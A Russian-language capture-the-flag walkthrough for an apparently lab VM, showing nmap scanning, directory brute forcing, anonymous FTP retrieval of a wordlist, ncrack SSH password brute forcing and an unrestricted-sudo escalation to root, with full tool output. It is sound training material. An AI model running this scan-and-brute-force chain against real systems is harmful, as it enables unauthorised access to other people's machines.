Цель - получить права доступа пользователя root(сложность: Medium)

Решение:

1.Находим IP-адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.6

2.Сканируем Жертву на порты:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.6 -oN PortQuestCTF_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-30 05:17 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Initiating ARP Ping Scan at 05:17
  Scanning 10.0.2.6 [1 port]
  Completed ARP Ping Scan at 05:17, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 05:17
  Completed Parallel DNS resolution of 1 host. at 05:17, 2.00s elapsed
  Initiating SYN Stealth Scan at 05:17
  Scanning 10.0.2.6 [65535 ports]
  Discovered open port 1005/tcp on 10.0.2.6
  Discovered open port 5547/tcp on 10.0.2.6
  Discovered open port 4578/tcp on 10.0.2.6
  Completed SYN Stealth Scan at 05:17, 8.06s elapsed (65535 total ports)
  Initiating Service scan at 05:17
  Scanning 3 services on 10.0.2.6
  Completed Service scan at 05:17, 11.04s elapsed (3 services on 1 host)
  NSE: Script scanning 10.0.2.6.
  Initiating NSE at 05:17
  NSE: [ftp-bounce] PORT response: 500 Illegal PORT command.
  Completed NSE at 05:17, 0.56s elapsed
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.08s elapsed
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Nmap scan report for 10.0.2.6
  Host is up (0.00022s latency).
  Not shown: 65532 closed tcp ports (reset)
  PORT     STATE SERVICE VERSION
  1005/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
  | http-methods: 
  |_  Supported Methods: HEAD GET POST OPTIONS
  |_http-server-header: Apache/2.4.29 (Ubuntu)
  |_http-title: 404 Not Found
  4578/tcp open  ftp     vsftpd 3.0.3
  | ftp-anon: Anonymous FTP login allowed (FTP code 230)
  |_-rw-r--r--    1 0        0           39000 Aug 02  2024 wordlist.txt
  | ftp-syst: 
  |   STAT: 
  | FTP server status:
  |      Connected to 10.0.2.15
  |      Logged in as ftp
  |      TYPE: ASCII
  |      No session bandwidth limit
  |      Session timeout in seconds is 300
  |      Control connection is plain text
  |      Data connections will be plain text
  |      At session startup, client count was 3
  |      vsFTPd 3.0.3 - secure, fast, stable
  |_End of status
  5547/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   2048 08:a2:0c:48:58:f1:ff:50:9e:a7:b2:08:44:ff:0a:dd (RSA)
  |   256 8b:ac:89:2e:7b:5d:4c:2d:fa:e8:76:35:5a:ce:37:2e (ECDSA)
  |_  256 c5:af:c8:8c:8b:f2:11:83:0f:59:51:b4:a4:de:e6:29 (ED25519)
  MAC Address: 08:00:27:92:D8:18 (Oracle VirtualBox virtual NIC)
  Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Initiating NSE at 05:17
  Completed NSE at 05:17, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 22.18 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.Сделаем брутфорс директорий по 80му порту:
```bash
  feroxbuster -u http://10.0.2.6:1005/
```
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.6:1005/
   🚩  In-Scope Url          │ 10.0.2.6
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       31w      272c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET        9l       28w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       48l       91w     1073c http://10.0.2.6:1005/
  301      GET        9l       28w      312c http://10.0.2.6:1005/secret => http://10.0.2.6:1005/secret/
  [####################] - 30s    60001/60001   0s      found:2       errors:29289  
  [####################] - 29s    30000/30000   1036/s  http://10.0.2.6:1005/ 
  [####################] - 29s    30000/30000   1036/s  http://10.0.2.6:1005/secret/
```

4.Перейдя в директорию /secret, видим файл hint.txt. Там записано:
```bash
  username - jesse
  passwd - ?
```
5.Так же заметим, что при сканировании портов, был открыт ftp и там лежит wordlist.txt. скачаем его на нашу атакующую машину:
```bash
  └─$ ftp 10.0.2.6 4578
Connected to 10.0.2.6.
220 (vsFTPd 3.0.3)
Name (10.0.2.6:_ZH_): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||29793|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0           39000 Aug 02  2024 wordlist.txt
226 Directory send OK.
ftp> get wordlist.txt
local: wordlist.txt remote: wordlist.txt
229 Entering Extended Passive Mode (|||46285|)
150 Opening BINARY mode data connection for wordlist.txt (39000 bytes).
100% |************************************************************************************************************************************************| 39000       11.58 MiB/s    00:00 ETA
226 Transfer complete.
39000 bytes received in 00:00 (7.91 MiB/s)
ftp> exit
221 Goodbye.
```
```bash
  less wordlist.txt
  ...
  Rc>j/T7G7beB
  bllSq{u~uZ\/
  KP,?0egjSN+j
  KTD&$b\S8OQw
  ?-$-?RgtCIBN
  %!JSp3k$!\hJ
  r<s)N<xlA9dG
  %OnB&]Mtno<Y
  K[#*92`U,no}
  ]_D^4*V6QZr3
  ^{H,e.Wz_5tZ
  q|[`)+u1%esN
  .=^:3_0q/}0'
  MN^L;ZCmEDKZ
  -Rw+`FZ9JQIb
  Ws`yUVL0ZVKF
  aHgh?dDL=&Z8
  xphHn#2Ya>p}
  i/jLsB`mJT4t
  O&#dLK+glG?X
  M1mI~hML\B%'
  fo7Rb(^cl*93
  >K~nE#?:\sl-
  aTOzE<IKoKTL
  W1'P*.O!7iUB
  3r#/~]4Ff]M0
  w)}bTC$.[Mb}
  mQ,l5p!dHG7l
  t</"[Fyf&ife
  *f_$,l.Jt-J]
  @7E,"soI{IKU
  P,rEtpz%Gze'
  u5IQ>xn?6$gt
  f);Y=T&>3e'$
  +Ii;j+(XVe]h
  7=h?N.Sv2gDZ
  BBwy2Q9{:b[T
  Cq1bvhwhX+`c
  P~$5Px&kR{OF
  ...
```
6.Видим, что в файле, по-видимому, пароли. попробуем войти по ssh с помощью брутфорса:
```bash
  └─$ ncrack -T5 -p ssh:5547 -u jesse -P wordlist.txt -f -v 10.0.2.6

  Starting Ncrack 0.7 ( http://ncrack.org ) at 2026-07-30 06:16 EDT
  
  Discovered credentials on ssh://10.0.2.6:5547 'jesse' '1bkpS!XNZpo<'
  ssh://10.0.2.6:5547 finished.
  
  Discovered credentials for ssh on 10.0.2.6 5547/tcp:
  10.0.2.6 5547/tcp ssh: 'jesse' '1bkpS!XNZpo<'
  
  Ncrack done: 1 service scanned in 327.02 seconds.
  Probes sent: 801 | timed-out: 0 | prematurely-closed: 315
  
  Ncrack finished.
```
```bash
  ssh jesse@10.0.2.6 -p5547
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  jesse@10.0.2.6's password: 
  Welcome to Ubuntu 18.04 LTS (GNU/Linux 4.15.0-213-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/advantage
  
    System information as of Thu Jul 30 10:28:37 UTC 2026
  
    System load:  0.0                Processes:             101
    Usage of /:   18.5% of 24.44GB   Users logged in:       0
    Memory usage: 9%                 IP address for enp0s3: 10.0.2.6
    Swap usage:   0%
  
  
   * Canonical Livepatch is available for installation.
     - Reduce system reboots and improve kernel security. Activate at:
       https://ubuntu.com/livepatch
  
  134 packages can be updated.
  43 updates are security updates.
  
  New release '20.04.6 LTS' available.
  Run 'do-release-upgrade' to upgrade to it.
  
  
  Last login: Tue Jul 21 07:22:30 2026 from 10.0.2.15
  jesse@ctf:~$ sudo -l
  Matching Defaults entries for jesse on ctf:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User jesse may run the following commands on ctf:
      (ALL) NOPASSWD: ALL
      (ALL) NOPASSWD: ALL
      (ALL) NOPASSWD: ALL
      (ALL) NOPASSWD: ALL
  jesse@ctf:~$
```

6.Теперь нужно определить векторы повышения привелегий. Посмотрим что мы можем исполнять без sudo:
```bash
  sudo -l
  Matching Defaults entries for jesse on ctf:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User jesse may run the following commands on ctf:
      (ALL) NOPASSWD: ALL
      (ALL) NOPASSWD: ALL
      (ALL) NOPASSWD: ALL
      (ALL) NOPASSWD: ALL
```
Отлично, у нас свободное выполнение команд

7.проверим по whoami и id:
```bash
  jesse@ctf:~$ id
  uid=1001(jesse) gid=1005(jesse) groups=1005(jesse)
  jesse@ctf:~$ sudo whoami
  root
  jesse@ctf:~$ cd /root
  -bash: cd: /root: Permission denied
```
Ага, то есть мы root, но у нас нет прав на прямой доступ к директории /root через cd. Просто нужно получить интерактивную root-оболочку:
```bash
  jesse@ctf:~$ sudo -i
  root@ctf:~# cd /
  root@ctf:/# cd root
  root@ctf:~# ls
  root.txt
  root@ctf:~# cat root.txt 
     (  )   /\   _                 (     
      \ |  (  \ ( \.(               )                      _____
    \  \ \  `  `   ) \             (  ___                 / _   \
   (_`    \+   . x  ( .\            \/   \____-----------/ (o)   \_
  - .-               \+  ;          (  O                           \____
                            )        \_____________  `              \  /
  (__                +- .( -'.- <. - _  VVVVVVV VV V\                 \/
  (_____            ._._: <_ - <- _  (--  _AAAAAAA__A_/                  |
    .    /./.+-  . .- /  +--  - .     \______________//_              \_______
    (__ ' /x  / x _/ (                                  \___'          \     /
   , x / ( '  . / .  /                                      |           \   /
      /  /  _/ /    +                                      /              \/
     '  (__/                                             /                  \
  
                          CTF{P0RT_QU3ST_CTF}}
```
